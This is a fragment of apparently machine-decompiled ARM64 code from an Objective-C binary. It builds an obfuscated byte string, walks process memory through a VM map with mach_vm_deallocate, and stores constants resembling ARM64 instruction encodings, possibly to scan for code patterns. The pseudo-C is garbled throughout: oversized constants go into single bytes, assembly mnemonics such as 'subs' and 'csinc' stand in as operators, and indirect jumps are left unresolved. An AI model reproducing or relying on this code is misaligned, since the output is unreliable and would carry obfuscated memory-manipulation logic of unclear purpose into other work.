    *(uint8_t *)(0x101fa1a70 + 0x36) = 0xa;  /* 0x1013d6308 */
    *(uint8_t *)(0x101fa1a70 + 0x37) = 0xf7;  /* 0x1013d6320 */
    *(uint8_t *)(0x101fa19f0) = 0x7f;  /* 0x1013d6348 */
    *(uint8_t *)(0x101fa19f0 + 0x1) = 0xfd & (0x8b | ~ 0xf9);  /* 0x1013d636c */
    *(uint8_t *)(0x101fa19f0 + 0x2) = (0x8e & ~ 0x94) | 0x10 ^ 0x7f;  /* 0x1013d6388 */
    *(uint8_t *)(0x101fa19f0 + 0x3) = (0x5e & ~ 0x38) | 0x20;  /* 0x1013d6398 */
    *(uint8_t *)(0x101fa19f0 + 0x4) = 0x6c;  /* 0x1013d63a4 */
    *(uint8_t *)(0x101fa19f0 + 0x5) = 0x2 | (0xbc & ~ 0x2a);  /* 0x1013d63bc */
    *(uint8_t *)(0x101fa19f0 + 0x6) = 0x99;  /* 0x1013d63d8 */
    *(uint8_t *)(0x101fa19f0 + 0x7) = 0x68;  /* 0x1013d63e8 */
    *(uint8_t *)(0x101fa19f0 + 0x8) = 0x74;  /* 0x1013d63f8 */
    *(uint8_t *)(0x101fa19f0 + 0x9) = 0x3a;  /* 0x1013d6404 */
    *(uint8_t *)(0x101fa19f0 + 0xa) = 0x20;  /* 0x1013d6410 */
    *(uint8_t *)(0x101fa19f0 + 0xb) = (0x36 & ~ 0xe) | 0x8 ^ 0x5d;  /* 0x1013d6434 */
    *(uint8_t *)(0x101fa19f0 + 0xc) = 0x6e;  /* 0x1013d6440 */
    *(uint8_t *)(0x101fa19f0 + 0xd) = 0x74;  /* 0x1013d6450 */
    /* 0x1013d645c: bfxil w12, w9, #0, #6 */
    *(uint8_t *)(0x101fa19f0 + 0xe) = 0xb2;  /* 0x1013d6460 */
    *(uint8_t *)(0x101fa19f0 + 0xf) = 0x79;  /* 0x1013d646c */
    *(uint8_t *)(0x101fa19f0 + 0x10) = 0x5f;  /* 0x1013d6478 */
    *(uint8_t *)(0x101fa19f0 + 0x11) = 0x72;  /* 0x1013d6488 */
    *(uint8_t *)(0x101fa19f0 + 0x12) = 0x65;  /* 0x1013d649c */
    *(uint8_t *)(0x101fa19f0 + 0x13) = 0x69;  /* 0x1013d64b4 */
    *(uint8_t *)(0x101fa19f0 + 0x14) = (0x32 | ~ 0xa9) & 0xed;  /* 0x1013d64d0 */
    *(uint8_t *)(0x101fa19f0 + 0x15) = (0x2d & ~ 0x6d) | 0x40 ^ 0x1f;  /* 0x1013d64ec */
    *(uint8_t *)(0x101fa19f0 + 0x16) = 0xcccccc65;  /* 0x1013d64f8 */
    *(uint8_t *)(0x101fa19f0 + 0x17) = 0x78;  /* 0x1013d6518 */
    *(uint8_t *)(0x101fa19f0 + 0x18) = 0x22222263;  /* 0x1013d6524 */
    *(uint8_t *)(0x101fa19f0 + 0x19) = 0xffffffffffffffef;  /* 0x1013d6540 */
    *(uint8_t *)(0x101fa19f0 + 0x1a) = 0x88 | (0x57 & ~ 0xd8);  /* 0x1013d6550 */
    *(uint8_t *)(0x101fa19f0 + 0x1b) = 0xffffff74;  /* 0x1013d655c */
    *(uint8_t *)(0x101fa19f0 + 0x1c) = 0x22222269;  /* 0x1013d6568 */
    *(uint8_t *)(0x101fa19f0 + 0x1d) = 0x6f;  /* 0x1013d6578 */
    *(uint8_t *)(0x101fa19f0 + 0x1e) = 0x6f;  /* 0x1013d658c */
    *(uint8_t *)(0x101fa19f0 + 0x1f) = 0x70;  /* 0x1013d65a8 */
    *(uint8_t *)(0x101fa19f0 + 0x20) = 0x7f;  /* 0x1013d65bc */
    *(uint8_t *)(0x101fa19f0 + 0x21) = (0x5e & ~ 0xd) | 0x1 ^ 0x32;  /* 0x1013d65d0 */
    *(uint8_t *)(0x101fa19f0 + 0x22) = 0x6d;  /* 0x1013d65dc */
    *(uint8_t *)(0x101fa19f0 + 0x23) = (0x67 & ~ 0x2) | 0x0;  /* 0x1013d65f8 */
    *(uint8_t *)(0x101fa19f0 + 0x24) = (0x8c & ~ 0xb1) | 0x31;  /* 0x1013d6614 */
    *(uint8_t *)(0x101fa19f0 + 0x25) = 0x25;  /* 0x1013d6620 */
    *(uint8_t *)(0x101fa19f0 + 0x26) = (0x9e & ~ 0xde) | 0x40;  /* 0x1013d6634 */
    *(uint8_t *)(0x101fa19f0 + 0x27) = 0x20;  /* 0x1013d664c */
    *(uint8_t *)(0x101fa19f0 + 0x28) = 0x81 | (0x6e & ~ 0xe3);  /* 0x1013d6660 */
    *(uint8_t *)(0x101fa19f0 + 0x29) = 0x65;  /* 0x1013d666c */
    *(uint8_t *)(0x101fa19f0 + 0x2a) = 0x61;  /* 0x1013d6678 */
    *(uint8_t *)(0x101fa19f0 + 0x2b) = 0x73;  /* 0x1013d6688 */
    *(uint8_t *)(0x101fa19f0 + 0x2c) = (0xbd & ~ 0xd2) | 0x42;  /* 0x1013d66a4 */
    *(uint8_t *)(0x101fa19f0 + 0x2d) = (0x14 | ~ 0x85) & 0xef;  /* 0x1013d66b8 */
    *(uint8_t *)(0x101fa19f0 + 0x2e) = 0x3d;  /* 0x1013d66c4 */
    *(uint8_t *)(0x101fa19f0 + 0x2f) = 0xfffffffffffffffd;  /* 0x1013d66d8 */
    *(uint8_t *)(0x101fa19f0 + 0x30) = (0x4e & ~ 0x28) | 0x20 ^ 0x26;  /* 0x1013d66fc */
    *(uint8_t *)(0x101fa19f0 + 0x31) = 0xa;  /* 0x1013d6714 */
    *(uint8_t *)(0x101fa19f0 + 0x32) = (0xed & ~ 0xed) | 0x0;  /* 0x1013d6720 */
    *(uint64_t *)(0x102083f60) = 0x1;  /* 0x1013d6728 */
    *(uint64_t *)(frame + 0xc1fffd28) = (frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20;  /* 0x1013d675c */
    *(uint64_t *)(frame + 0xc1fffd30) = (frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20;  /* 0x1013d6768 */
    _objc_retain(0x26);  /* 0x1013d6774 */
    *(uint64_t *)(frame + 0xc1fffcf8) = 0;  /* 0x1013d6778 */
    *(uint64_t *)(frame + 0xc1fffcf0) = 0;  /* 0x1013d677c */
    uint64_t t_6780 = sub_1013bc414(0, 0xbc, 0x74, 0xeb, 0x89, 0xd2);  /* 0x1013d6780 */
    *(uint64_t *)(frame + 0xc1fffd48) = t_6780;  /* 0x1013d6784 */
    *(uint64_t *)(frame + 0xc1ffff74) = (cK7xN3pH9w == 0x0 ? 1 : 0);  /* 0x1013d67a0 */
    if ((cK7xN3pH9w == 0x0 ) goto L_1013d6830;  /* 0x1013d67b4 */
    goto L_1013d67b8;  /* 0x1013d67b4 */
    uint64_t t_67bc = sub_101418fec(cK7xN3pH9w, 0xbc, 0x74, 0xeb, 0x89, 0xd2);  /* 0x1013d67bc */
    *(uint64_t *)(frame + 0xc1ffff64) = (t_67bc == 0x0 ? 1 : 0);  /* 0x1013d67d8 */
    if ((t_67bc == 0x0 ) goto L_1013d6830;  /* 0x1013d67e8 */
    goto L_1013d67ec;  /* 0x1013d67e8 */
    uint64_t t_67f0 = sub_101418fe8(t_67bc, 0xbc, 0x74, 0xeb, 0x89, 0xd2);  /* 0x1013d67f0 */
    *(uint64_t *)(frame + 0xc1ffff54) = (t_67f0 == 0x0 ? 1 : 0);  /* 0x1013d6808 */
    if ((t_67f0 == 0x0 ) goto L_1013d6830;  /* 0x1013d681c */
    goto L_1013d6820;  /* 0x1013d681c */
    uint64_t t_6824 = sub_101418ed8(t_67f0, 0xbc, 0x74, 0xeb, 0x89, 0xd2);  /* 0x1013d6824 */
    *(uint64_t *)(frame + 0xc1fffd38) = t_67bc;  /* 0x1013d6830 */
    *(uint64_t *)(frame + 0xc1fffd50) = t_6824;  /* 0x1013d6834 */
    uint64_t t_6844 = sub_1013bbf58(0x61, 0xbc, 0x74, 0xeb, 0x89, 0xd2);  /* 0x1013d6844 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20) = 0;  /* 0x1013d6854 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 + 0x8) = (frame + 0xc1fffcf0) - 0x20;  /* 0x1013d6854 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 + 0x10) = 0x20000000;  /* 0x1013d6860 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 + 0x18) = 0;  /* 0x1013d6864 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20) = 0;  /* 0x1013d6868 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 + 0x8) = (frame + 0xc1fffcf0) - 0x20 - 0x20;  /* 0x1013d6868 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 + 0x10) = 0x20000000;  /* 0x1013d686c */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 + 0x18) = 0;  /* 0x1013d6870 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20) = 0;  /* 0x1013d6874 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 + 0x8) = (frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20;  /* 0x1013d6874 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 + 0x10) = 0x20000000;  /* 0x1013d6878 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 + 0x18) = 0;  /* 0x1013d687c */
    self->_vmMap = t_6824;  /* 0x1013d688c */
    /* 0x1013d6894: ccmp x11, #0, #4, ne */
    *(uint64_t *)(frame + 0xc1ffff34) = 0x0;  /* 0x1013d689c */
    goto L_1013d68b8;  /* dispatch[0] */  /* 0x1013d68b4 */
    /* 0x1013d68c8: pacda x10, x9 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40) = *(uint64_t *)(0x101930000 + 0xe68);  /* 0x1013d68cc */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 + 0x8) = 0xc2000000;  /* 0x1013d68d8 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 + 0x10) = 0x1c33d7000;  /* 0x1013d68f4 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 + 0x18) = 0x1c3934000;  /* 0x1013d68f4 */
    uint64_t t_6910 = sub_1013e2060(t_6824, (frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40, 0x74, 0xeb, 0x89, 0xd2);  /* 0x1013d6910 */
    *(uint64_t *)(frame + 0xc1ffff24) = ((*(uint64_t *)((*(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 + 0x8)) + 0x18)) == 0xc2000000 ? 1 : 0);  /* 0x1013d6924 */
    uint64_t v9_692c = *(uint64_t *)((*(uint64_t *)(frame + 0xe1fffe30)) + ((*(uint64_t *)((*(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 + 0x8)) + 0x18)) == 0xc2000000 ? 1 : 0));  /* 0x1013d692c */
    goto *(v9_692c);  /* unresolved indirect jump */  /* 0x1013d693c */
    uint64_t v0_6968 = (*(uint64_t *)((*(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 + 0x8)) + 0x18)) - 0xa84f535100a40000 + (*(uint32_t *)(0x1c40f8000)) + 0xa84f535100a40000;  /* 0x1013d6968 */
    uint64_t t_696c = sub_1013e5cc4(v0_6968, (frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40, 0x74, 0xeb, 0x89, 0xd2);  /* 0x1013d696c */
    uint64_t t_6990 = sub_1013e5c94((*(uint64_t *)((*(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 + 0x8)) + 0x18)) + (*(uint32_t *)(0x1c40f8000)), (frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40, 0x74, 0xeb, 0x89, 0xd2);  /* 0x1013d6990 */
    *(uint64_t *)(frame + 0xc1fffd00) = t_6990;  /* 0x1013d6998 */
    *(uint64_t *)(frame + 0xc1fffd08) = t_696c;  /* 0x1013d6998 */
L_1013d699c:;
    *(uint64_t *)(frame + 0xc1fffd10) = 0;  /* 0x1013d69ac */
    *(uint64_t *)(frame + 0xc1fffd18) = 0;  /* 0x1013d69ac */
    uint64_t t_69bc = sub_1013e2ee8(self->_vmMap, *(uint64_t *)((*(uint64_t *)((frame + 0xc1fffcf0) - 0x20 + 0x8)) + 0x18), 0x74, 0xeb, 0x89, 0xd2);  /* 0x1013d69bc */
    *(uint64_t *)(frame + 0xc1fffd18) = *(uint8_t *)(t_696c + 0x18);  /* 0x1013d69d0 */
    *(uint64_t *)(frame + 0xc1ffff14) = *(uint8_t *)(t_696c + 0x18);  /* 0x1013d69d4 */
    goto *(*(uint64_t *)((*(uint64_t *)(frame + 0xe1fffe20)) + *(uint8_t *)(t_696c + 0x18)));  /* unresolved indirect jump */  /* 0x1013d69dc */
    *(uint64_t *)(frame + 0xc1fffd10) = 0;  /* 0x1013d69e0 */
    goto L_1013d6a3c;  /* 0x1013d69e4 */
L_1013d69e8:;
    *(uint64_t *)(frame + 0xc1fffdd4) = (t_696c == 0xc2000000 ? 1 : 0);  /* 0x1013d6a00 */
    if ((t_696c == 0xc2000000 ) goto L_1013d6ed4;  /* 0x1013d6a10 */
    goto L_1013d6e2c;  /* 0x1013d6a10 */
    *(uint64_t *)(frame + 0xc1fffd10) = *(uint32_t *)(*(uint64_t *)(0xc2000000 + 0x10));  /* 0x1013d6a1c */
    _mach_vm_deallocate(*(uint32_t *)(*(uint64_t *)(0x101931000 + 0xb0)), *(uint64_t *)(0xc2000000 + 0x10), *(uint64_t *)(*(uint64_t *)(0x101931000 + 0x148)));  /* 0x1013d6a38 */
L_1013d6a3c:;
    *(uint64_t *)(frame + 0xc1fffd30) = 0;  /* 0x1013d6a44 */
    uint64_t t_6a54 = sub_1013e2ee8(self->_vmMap, *(uint64_t *)(frame + 0xc1fffd20), *(uint64_t *)(*(uint64_t *)(0x101931000 + 0x148)), 0xeb, 0x89, 0xd2);  /* 0x1013d6a54 */
    *(uint64_t *)(frame + 0xc1fffe74) = *(uint8_t *)(0xc2000000 + 0x18);  /* 0x1013d6a64 */
    goto *(*(uint64_t *)((*(uint64_t *)(0xc2000000 + 0x80)) + *(uint8_t *)(0xc2000000 + 0x18)));  /* unresolved indirect jump */  /* 0x1013d6a6c */
    *(uint64_t *)(frame + 0xc1fffd30) = 0;  /* 0x1013d6a70 */
    goto L_1013d6b20;  /* 0x1013d6a78 */
L_1013d6a7c:;
    *(uint64_t *)(frame + 0xc1fffd30) = 0;  /* 0x1013d6a80 */
    uint64_t t_6a88 = sub_1013bbf58(t_696c, *(uint64_t *)(frame + 0xc1fffd20), *(uint64_t *)(*(uint64_t *)(0x101931000 + 0x148)), 0xeb, 0x89, 0xd2);  /* 0x1013d6a88 */
    *(uint64_t *)(frame + 0xc1fffd30) = *(uint32_t *)((*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x140))) | ~ t_6a88 + 0xc2000000);  /* 0x1013d6aa8 */
    uint64_t t_6ab4 = sub_1013bbf58(t_696c, *(uint64_t *)(frame + 0xc1fffd20), *(uint64_t *)(*(uint64_t *)(0x101931000 + 0x148)), 0xeb, 0x89, 0xd2);  /* 0x1013d6ab4 */
    *(uint64_t *)(frame + 0xc1fffcf0) = *(uint64_t *)((*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x140))) & t_6ab4 + 0xc2000000);  /* 0x1013d6ad4 */
    *(uint64_t *)(frame + 0xc1fffcf8) = *(uint32_t *)((*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x140))) & t_6ab4 + 0xc2000000 + 0x8);  /* 0x1013d6ae0 */
    _mach_vm_deallocate(*(uint32_t *)(*(uint64_t *)(0x101931000 + 0xb0)), *(uint64_t *)(0xc2000000 + 0x10), *(uint64_t *)(*(uint64_t *)(0x101931000 + 0x148)));  /* 0x1013d6af8 */
    /* 0x1013d6b18: ccmp x11, x9, #0, eq */
    uint64_t v21_6b1c = ((*(uint64_t *)((*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x140))) & t_6ab4 + 0xc2000000)) == (*(uint64_t *)(0x1c3fa1000)) ? 1 : 0);  /* 0x1013d6b1c */
L_1013d6b20:;
L_1013d6b2c:;
    uint64_t v11_6b50 = ((*(uint64_t *)((*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x140))) & t_6ab4 + 0xc2000000)) < (*(uint64_t *)(0x1c3fa1000)) ? 0 : (*(uint64_t *)(frame + 0xc1fffd20)) subs (*(uint64_t *)((*(uint64_t *)((frame + 0xc1fffcf0) - 0x20 + 0x8)) + 0x18)));  /* 0x1013d6b50 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x28) = *(uint64_t *)(frame + 0xc1fffd20);  /* 0x1013d6b58 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x30) = v11_6b50;  /* 0x1013d6b58 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x18) = 0x8c;  /* 0x1013d6b5c */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x20) = t_6990;  /* 0x1013d6b5c */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x8) = *(uint64_t *)((*(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 + 0x8)) + 0x18);  /* 0x1013d6b68 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x10) = *(uint64_t *)((*(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 + 0x8)) + 0x18);  /* 0x1013d6b68 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20) = *(uint64_t *)((*(uint64_t *)((frame + 0xc1fffcf0) - 0x20 + 0x8)) + 0x18);  /* 0x1013d6b6c */
    id r_6b78 = objc_msgSend(*(uint64_t *)(frame + 0xc1fffd20), 0xc2000000);  /* 0x1013d6b78 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x10) = *(uint8_t *)(0xc2000000 + 0x18);  /* 0x1013d6b88 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x18) = *(uint32_t *)(*(uint64_t *)(0xc2000000 + 0x10));  /* 0x1013d6b88 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x8) = *(uint64_t *)((*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x140))) & t_6ab4 + 0xc2000000);  /* 0x1013d6b90 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20) = *(uint32_t *)((*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x140))) & t_6ab4 + 0xc2000000 + 0x8);  /* 0x1013d6b98 */
    id r_6bac = objc_msgSend(*(uint64_t *)(frame + 0xc1fffd40), 0xc2000000);  /* 0x1013d6bac */
    goto L_1013d6e2c;  /* 0x1013d6bb4 */
L_1013d6bb8:;
    *(uint64_t *)(frame + 0xc1fffe94) = 0x1;  /* 0x1013d6bc4 */
    goto *(*(uint64_t *)((*(uint64_t *)((*(uint8_t *)(0xc2000000 + 0x18)) + 0xa0)) + 0x1));  /* unresolved indirect jump */  /* 0x1013d6bd4 */
    uint64_t t_6bdc = (uint64_t)_objc_begin_catch(r_6bac, 0xc2000000, 0x1c3fa2000);  /* 0x1013d6bdc */
    uint64_t t_6be4 = (uint64_t)_objc_retainAutoreleasedReturnValue(t_6bdc);  /* 0x1013d6be4 */
    id r_6bf4 = [t_6be4 name:0x1c3fa2000];  /* 0x1013d6bf4 */
    uint64_t t_6bfc = (uint64_t)_objc_retainAutoreleasedReturnValue(r_6bf4);  /* 0x1013d6bfc */
    id r_6c10 = [t_6be4 reason:0x1c3fa2000];  /* 0x1013d6c10 */
    uint64_t t_6c18 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_6c10);  /* 0x1013d6c18 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + -0x10) = t_6bfc;  /* 0x1013d6c28 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + -0x8) = t_6c18;  /* 0x1013d6c28 */
    id r_6c38 = [result appendFormat:0x1c3fa1000];  /* 0x1013d6c38 */
    _objc_release(t_6c18);  /* 0x1013d6c44 */
    _objc_release(t_6bfc);  /* 0x1013d6c4c */
    _objc_release(t_6be4);  /* 0x1013d6c54 */
    _objc_end_catch(0, @selector(appendFormat:), 0x1c3fa1000);  /* 0x1013d6c58 */
    goto L_1013d6a3c;  /* 0x1013d6c68 */
L_1013d6c6c:;
    goto L_1013d7138;  /* 0x1013d6c6c */
L_1013d6c70:;
    goto L_1013d7144;  /* 0x1013d6c70 */
L_1013d6c74:;
    *(uint64_t *)(frame + 0xc1fffed4) = 0x0;  /* 0x1013d6c84 */
    goto *(*(uint64_t *)((*(uint64_t *)(frame + 0x183fffde0)) + 0x0));  /* unresolved indirect jump */  /* 0x1013d6c94 */
    uint64_t t_6c9c = (uint64_t)_objc_begin_catch(0, @selector(appendFormat:), 0x1c3fa1000);  /* 0x1013d6c9c */
    uint64_t t_6ca4 = (uint64_t)_objc_retainAutoreleasedReturnValue(t_6c9c);  /* 0x1013d6ca4 */
    id r_6cb4 = [t_6ca4 name:0x1c3fa1000];  /* 0x1013d6cb4 */
    uint64_t t_6cbc = (uint64_t)_objc_retainAutoreleasedReturnValue(r_6cb4);  /* 0x1013d6cbc */
    id r_6cd0 = [t_6ca4 reason:0x1c3fa1000];  /* 0x1013d6cd0 */
    uint64_t t_6cd8 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_6cd0);  /* 0x1013d6cd8 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + -0x10) = t_6cbc;  /* 0x1013d6ce8 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + -0x8) = t_6cd8;  /* 0x1013d6ce8 */
    id r_6cf8 = [*(uint64_t *)(frame + 0xc1fffd70) appendFormat:0x1c3fa1000];  /* 0x1013d6cf8 */
    _objc_release(t_6cd8);  /* 0x1013d6d04 */
    _objc_release(t_6cbc);  /* 0x1013d6d0c */
    _objc_release(t_6ca4);  /* 0x1013d6d14 */
    _objc_end_catch(0, @selector(appendFormat:), 0x1c3fa1000);  /* 0x1013d6d18 */
    *(uint64_t *)(frame + 0xc1fffd20) = 0;  /* 0x1013d6d1c */
    goto L_1013d699c;  /* 0x1013d6d28 */
L_1013d6d2c:;
    goto L_1013d7138;  /* 0x1013d6d2c */
L_1013d6d30:;
    *(uint64_t *)(frame + 0xc1ffff14) = 0x0;  /* 0x1013d6d3c */
    goto *(*(uint64_t *)((*(uint64_t *)(frame + 0x183fffe20)) + 0x0));  /* unresolved indirect jump */  /* 0x1013d6d4c */
    uint64_t t_6d54 = (uint64_t)_objc_begin_catch(0, @selector(appendFormat:), 0x1c3fa1000);  /* 0x1013d6d54 */
    uint64_t t_6d5c = (uint64_t)_objc_retainAutoreleasedReturnValue(t_6d54);  /* 0x1013d6d5c */
    id r_6d6c = [t_6d5c name:0x1c3fa1000];  /* 0x1013d6d6c */
    uint64_t t_6d74 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_6d6c);  /* 0x1013d6d74 */
    id r_6d88 = [t_6d5c reason:0x1c3fa1000];  /* 0x1013d6d88 */
    uint64_t t_6d90 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_6d88);  /* 0x1013d6d90 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + -0x10) = t_6d74;  /* 0x1013d6da0 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + -0x8) = t_6d90;  /* 0x1013d6da0 */
    id r_6db0 = [*(uint64_t *)(frame + 0xc1fffd80) appendFormat:0x1c3fa1000];  /* 0x1013d6db0 */
    _objc_release(t_6d90);  /* 0x1013d6dbc */
    _objc_release(t_6d74);  /* 0x1013d6dc4 */
    _objc_release(t_6d5c);  /* 0x1013d6dcc */
    _objc_end_catch(0, @selector(appendFormat:), 0x1c3fa1000);  /* 0x1013d6dd0 */
    *(uint64_t *)(frame + 0xc1ffff24) = ((*(uint64_t *)((*(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 + 0x8)) + 0x18)) == 0xc2000000 ? 1 : 0);  /* 0x1013d6de4 */
    uint64_t v9_6df0 = *(uint64_t *)((*(uint64_t *)(frame + 0x183fffe60)) + ((*(uint64_t *)((*(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 + 0x8)) + 0x18)) == 0xc2000000 ? 1 : 0));  /* 0x1013d6df0 */
    goto *(v9_6df0);  /* unresolved indirect jump */  /* 0x1013d6e04 */
    [*(uint64_t *)(frame + 0xc1fffd90) appendFormat:0x1c3fa2000];  /* 0x1013d6e1c */
L_1013d6e2c:;
    *(uint64_t *)(frame + 0xc1fffe04) = 0x1 | (0x0 csinc 0) ^ 0xc2000000;  /* 0x1013d6e50 */
    goto *(dispatch_101fa2ae0[0x1 | (0x0 csinc 0) ^ 0xc2000000]);  /* table 101fa2ae0, 64 entries; first: 0x1013bcce0, 0x1013bcce8, 0x1013bce3c, 0x1013bcf64, 0x1013bcfbc, 0x1013bcff0 ... */  /* 0x1013d6e68 */
    uint64_t t_6e70 = sub_1013bbf58(t_6d74, @selector(appendFormat:), 0x1c3fa2000, 0xeb, 0x89, 0xd2);  /* 0x1013d6e70 */
    id r_6e8c = [0x101fa2ae0 kV4pD9sF2x:t_6e70 to:frame + 0xc1fffcf0 size:0xc2000000];  /* 0x1013d6e8c */
    *(uint64_t *)(frame + 0xc1fffdf4) = r_6e8c;  /* 0x1013d6e98 */
    goto *(dispatch_101fa2ae0[r_6e8c]);  /* table 101fa2ae0, 64 entries; first: 0x1013bcce0, 0x1013bcce8, 0x1013bce3c, 0x1013bcf64, 0x1013bcfbc, 0x1013bcff0 ... */  /* 0x1013d6ea8 */
    /* 0x1013d6ec8: ccmp x11, x9, #0, eq */
L_1013d6ed4:;
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x60) = 0xd65f0000;  /* 0x1013d6f04 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x50) = 0xdac10000;  /* 0x1013d6f18 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x58) = 0xaa100000;  /* 0x1013d6f18 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x40) = *(uint32_t *)((*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x140))) & t_6ab4 + 0xc2000000 + 0x8);  /* 0x1013d6f1c */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x48) = *(uint32_t *)((*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x140))) & t_6ab4 + 0xc2000000 + 0x8);  /* 0x1013d6f1c */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x30) = ((*(uint64_t *)(frame + 0xc1fffcf0)) == (*(uint64_t *)(0x1c3fa1000)) ? 1 : 0);  /* 0x1013d6f20 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x38) = *(uint32_t *)(frame + 0xc1fffcf0);  /* 0x1013d6f20 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x20) = t_6d74;  /* 0x1013d6f24 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x28) = 0xc2000000;  /* 0x1013d6f24 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x18) = 0;  /* 0x1013d6f34 */
    *(uint64_t *)((frame + 0xc1fffcf0) - 0x20 - 0x20 - 0x20 - 0x40 - 0x20 - 0x20 + 0x10) = *(uint32_t *)(*(uint64_t *)(0xc2000000 + 0x10));  /* 0x1013d6f3c */
